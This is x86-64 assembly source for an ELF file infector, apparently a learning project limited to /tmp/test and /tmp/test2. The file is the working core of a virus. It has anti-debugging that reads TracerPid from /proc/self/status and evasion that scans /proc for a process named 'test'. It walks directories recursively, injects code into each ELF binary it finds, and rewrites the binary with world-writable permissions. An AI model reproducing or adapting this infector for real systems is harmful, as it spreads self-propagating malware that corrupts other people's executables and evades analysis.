bits 64

%include "srcs/elf_struc.s"
%include "srcs/syscall_macros.s"

%define SEEK_END 2
%define SEEK_SET 0

%define M_RECURSIVE       1 << 0
%define M_INCLUDE_FOLDERS 1 << 1

extern inject_code
extern find_phdr
extern parse_elf
extern malloc
extern strlen
extern strcpy
extern strcmp
extern strchri
extern free
extern bzero

section .text
    global _start
    global skip_current_infection

_start:
    call is_traced
    cmp rax, 1
    je end_start

    call is_test_process_active
    cmp rax, 1
    je end_start

    sub rsp, 16
    mov rax, 0x7365742f706d742f ; /tmp/tes
    mov [rsp], rax
    mov word [rsp+8], 0x0074 ; t\0
    mov rdi, rsp
    lea rsi, [rel infect_file]
    mov rdx, M_RECURSIVE
    call explore_folder
    add rsp, 16

    sub rsp, 16
    mov rax, 0x7365742f706d742f ; /tmp/tes
    mov [rsp], rax
    mov dword [rsp+8], 0x003274 ; t2\0
    mov rdi, rsp
    lea rsi, [rel infect_file]
    mov rdx, M_RECURSIVE
    call explore_folder
    add rsp, 16

    end_start:
    exit 0

; rdi: file_name
infect_file:
    push rbp ; file_name
    push r13 ; elf_info
    push r14 ; code_buffer

    mov r13, 0 ; safety
    mov r14, 0 ; safety

    mov rbp, rdi

    call parse_elf
	mov r13, rax

	mov rdi, 0x1000 
	call malloc
    cmp rax, 0
    jle skip_current_infection

	mov r14, rax

	mov rdi, r13
	mov rsi, r14
	call inject_code

	mov rdi, r13
	mov rsi, r14
	mov rdx, rax
    mov r10, rbp
	call output_packed_elf

    skip_current_infection:

	mov rdi, r14
	mov rsi, 0x1000
	call free

    cmp r13, 0
    je skip_this_free
    mov rdi, qword [r13 + s_elf_info.file_buffer + s_file_buffer.buffer]
    mov rsi, qword [r13 + s_elf_info.file_buffer + s_file_buffer.size]
    call free

    skip_this_free:
    mov rdi, r13
    mov rsi, s_elf_info_size
    call free

    mov rax, 0

    pop r14
    pop r13
    pop rbp

    ret


is_traced:
    sub rsp, 32
    mov rax, 0x65732f636f72702f ; /proc/self/status\0
    mov [rsp], rax
    mov rax, 0x75746174732f666c
    mov [rsp + 8], rax
    mov word [rsp + 16], 0x073
    open rsp
    add rsp, 32
    cmp rax, 0
    jle is_traced_end_error
    mov rdi, rax
    sub rsp, 16
    mov rax, 0x6950726563617254 ; TracerPid\0
    mov [rsp], rax
    mov word [rsp + 8], 0x064
    mov rsi, rsp
    call parse_process_status
    add rsp, 16
    ret

    is_traced_end_error:
    mov rax, 0
    ret

; rdi fd for status
; rsi line to found
; return 1 if non zero
parse_process_status:
    push rbp
    push rbx
    push r12
    push r13

    mov rbp, rsi ; line
    mov rbx, rdi ; fd
    mov rdi, 0x1001
    call malloc
    cmp rax, 0
    jle error_parse
    mov r12, rax ; buff
    read rbx, r12, 0x1000
    mov byte [r12 + rax], 0
    close rbx
    mov rdi, rbp
    call strlen
    mov r13, rax ; line length
    jmp parse_value

    get_to_next_line:
    mov byte [r12 + r13], 0x67 ; fill the hole
    mov rdi, r12
    mov rsi, 0x0a
    call strchri
    cmp rax, 0
    jl end_parse
    lea r12, [r12 + rax + 1]
    jmp parse_value

    parse_value:
    mov byte [r12 + r13], 0
    mov rdi, r12
    mov rsi, rbp
    call strcmp
    cmp rax, 0
    je check_value
    jmp get_to_next_line

    loop_space:
    cmp r12, 0
    je end_parse
    cmp byte [r12], 9
    jne get_value
    lea r12, [r12 + 1]
    jmp loop_space

    check_value:
    lea r12, [r12 + r13 + 1]
    jmp loop_space

    error_parse:
    mov rax, -1
    jmp end_parse

    get_value:
    cmp byte [r12], 0x30
    je end_parse_ret_0
    jmp end_parse_ret_1

    end_parse_ret_1:
    mov rax, 1
    jmp end_parse

    end_parse_ret_0:
    mov rax, 0
    jmp end_parse

    end_parse:
    push rax
	mov rdi, r12
	mov rsi, 0x1001
	call free
    pop rax

    pop r13
    pop r12
    pop rbx
    pop rbp
    ret


;rax: 1 if test process is active else 0
is_test_process_active:
    sub rsp, 16
    mov rax, 0x000000636f72702f ; /proc\0\0\0
    mov [rsp], rax
    mov rdi, rsp
    lea rsi, [rel is_proc_folder_named_test]
    mov rdx, M_INCLUDE_FOLDERS
    call explore_folder
    add rsp, 16

    cmp rax, 0
    jl is_test_process_active_ret_0

    ret

    is_test_process_active_ret_0:
    mov rax, 0
    ret


;rdi: folder_name (with /proc/ prefix)

;rax: 1 if {folder_name}/comm is "test" else 0
is_proc_folder_named_test:
    push rbp ; fd
    push rbx ; read buffer
	push r12 ; concatenated name

    sub rsp, 16
    mov rbx, rsp

    sub rsp, 16
    mov qword [rsp], 0x000000006d6d6f63 ; comm\0\0\0\0
    mov rsi, rsp
    call concatenate_folder_and_file_name
    add rsp, 16
    cmp rax, 0
    jle is_proc_folder_named_test_ret_0

    mov r12, rax
    open r12

    mov rbp, rax

    cmp rbp, 0
    jl end

    mov rdi, rbx
    mov rsi, 16
    call bzero

    read rbp, rbx, 4

    sub rsp, 16
    mov rax, 0x0000000074736574 ; test\0\0\0\0
    mov [rsp], rax
    mov rdi, rbx
    mov rsi, rsp
    call strcmp
    add rsp, 16

    cmp rax, 0
    jne is_proc_folder_named_test_ret_0

    read rbp, rbx, 1
    cmp rax, 0
    je is_proc_folder_named_test_ret_1

    cmp byte [rbx], 10
    jne is_proc_folder_named_test_ret_0

    read rbp, rbx, 1
    cmp rax, 0
    je is_proc_folder_named_test_ret_1

    is_proc_folder_named_test_ret_0:
    mov rax, 0
    jmp end

    is_proc_folder_named_test_ret_1:
    mov rax, 1

    end:

    add rsp, 16
    push rax

    close rbp

	mov rdi, r12
	call strlen

	mov rdi, r12
	mov rsi, rax
	call free
    pop rax

	pop r12
    pop rbx
    pop rbp
    ret


; rdi: elf_info
; rsi: code_buffer
; rdx: injected_bytes
; r10: file_name
output_packed_elf:
    push rbp ; elf_info
    push rbx ; fd
    push r12 ; code_buffer
    push r13 ; injected_bytes
    push r14 ; zeros buffer
    push r15 ; file_name

    mov rbp, rdi
    mov r12, rsi
    mov r13, rdx
    mov r15, r10

    mov rdi, PAGE_SIZE
    call malloc
    cmp rax, 0
    jle abort_output_packed_elf

    mov r14, rax

    mov rax, SYS_OPEN
    mov rdi, r15
    mov rsi, 0o1 | 0o1000 | 0o100 ; O_WRONLY | O_TRUNC | O_CREAT
    mov rdx, 0o777 ; all rights
    syscall

    cmp rax, 0
    jl abort_output_packed_elf

    mov rbx, rax

    mov rax, SYS_WRITE
    mov rdi, rbx
    mov rsi, qword [rbp + s_elf_info.file_buffer + s_file_buffer.buffer]
    mov rdx, qword [rbp + s_elf_info.file_buffer + s_file_buffer.size]
    syscall

    mov rax, SYS_WRITE
    mov rdi, rbx
    mov rsi, r14
    mov edx, dword [rbp + s_elf_info.align_padding_len]
    syscall

    mov rax, SYS_WRITE
    mov rdi, rbx
    mov rsi, r12
    mov rdx, r13
    syscall

    close rbx
	mov rdi, r14
	mov rsi, PAGE_SIZE
	call free
    pop r15
    pop r14
    pop r13
    pop r12
    pop rbx
    pop rbp

    ret

abort_output_packed_elf:
    pop r15
    pop r14
    pop r13
    pop r12
    pop rbx
    pop rbp
    add rsp, 8 ; cancel original call, no ret needed
    jmp skip_current_infection


%define DIR_BUFF_SIZE 1024

%define DT_DIR 4

%macro ignore_folder 1
    push rdi
    sub rsp, 16
    mov dword [rsp], %1
    mov rsi, rsp
    call strcmp
    add rsp, 16
    pop rdi
    cmp rax, 0
    je ignore_explore
%endmacro

;rdi folder_name
;rsi file_callback (if return >0, stop loop)
;rdx mode (2 bits: least significant is recursivity,
;                  most significant is include folders in callback)

;rax callback return (or <= 0 if error or end)
explore_folder:
    push rbx ; buffer_getdents
    push rbp ; fd
    push r12 ; getdents bytes travelled
    push r13 ; file_callback
    push r14 ; concatenated file_name
    push r15 ; mode

    mov r13, rsi ; file_callback
    mov r15, rdx ; mode

    push rdi ; folder_name

    mov rdi, DIR_BUFF_SIZE
    call malloc
    cmp rax, 0
    jle explore_folder_end
    mov rbx, rax ; buffer_dir
    pop rdi
    push rdi
    open rdi
    cmp rax, 0
    jle explore_folder_end
    mov rbp, rax ; fd
    jmp explore_folder_loop

explore_folder_loop:
    mov rax, 217
    mov rdi, rbp
    mov rsi, rbx
    mov rdx, DIR_BUFF_SIZE
    syscall  ; getdents
    cmp rax, 0
    jle explore_folder_end
    mov r8, rax ; bytes read by getdents
    mov r12, 0 ; bytes travelled
    jmp loop_on_dir_files

loop_on_dir_files:
    cmp r8, r12
    jle explore_folder_loop
    lea rdi, [rbx + r12 + s_getdent.d_name] ; current_filename

    push r8

    ignore_folder 0x002e     ; .\0
    ignore_folder 0x00002e2e ; ..\0\0

    pop r8

    mov rsi, rdi
    pop rdi
    push rdi
    push r8
    call concatenate_folder_and_file_name
    cmp rax, 0
    jle explore_folder_end_pop_free

    mov r14, rax
    mov rdi, r14

    mov r8b, byte [rbx + r12 + s_getdent.d_type]
    cmp r8b, DT_DIR
    je manager_folder

    call r13
    cmp rax, 0
    jg explore_folder_end_pop_free
    jmp ignore_explore_free

    manager_folder:

    mov al, r15b
    and al, M_INCLUDE_FOLDERS
    jz skip_callback_for_folder
    call r13
    cmp rax, 0
    jg explore_folder_end_pop_free

    skip_callback_for_folder:
    mov al, r15b
    and al, M_RECURSIVE
    jz ignore_explore_free
    mov rsi, r13
    mov rdx, r15
    call explore_folder

    ignore_explore_free:
    mov rdi, r14
    call strlen
    mov rdi, r14
    mov rsi, rax
    call free
    ignore_explore:
    add r12w, word [rbx + r12 + s_getdent.d_reclen]
    adc r12, 0
    pop r8
    jmp loop_on_dir_files

explore_folder_end_pop_free:
    pop r8
    push rax
    mov rdi, r14
    call strlen
    mov rdi, r14
    mov rsi, rax
    call free
    pop rax
explore_folder_end:
    push rax
    cmp rbp, 3
    jl dont_close
    close rbp

    dont_close:
	mov rdi, rbx
	mov rsi, DIR_BUFF_SIZE
	call free
    pop rax

    pop rdi
    pop r15
    pop r14
    pop r13
    pop r12
    pop rbp
    pop rbx
    ret

; rdi: folder name
; rsi: file name
concatenate_folder_and_file_name:
    ; rbp: folder name
    ; rbx: file name
    ; r12: folder name size
    push rbp
    push rbx
    push r12

    mov rbp, rdi
    mov rbx, rsi

    call strlen
    mov r12, rax

    mov rdi, rbx
    call strlen

    mov rdi, r12
    add rdi, rax
    add rdi, 2  ; '/' and '\0'
    call malloc
    cmp rax, 0
    jle concatenate_folder_and_file_name_error

    mov rdi, rax
    mov rsi, rbp
    call strcpy
    push rax

    mov byte [rax + r12], 0x2f ; /
    lea rdi, [rax + r12 + 1]
    mov rsi, rbx
    call strcpy

    pop rax

    jmp concatenate_folder_and_file_name_end

    concatenate_folder_and_file_name_error:
    mov rax, 0

    concatenate_folder_and_file_name_end:
    pop r12
    pop rbx
    pop rbp

    ret

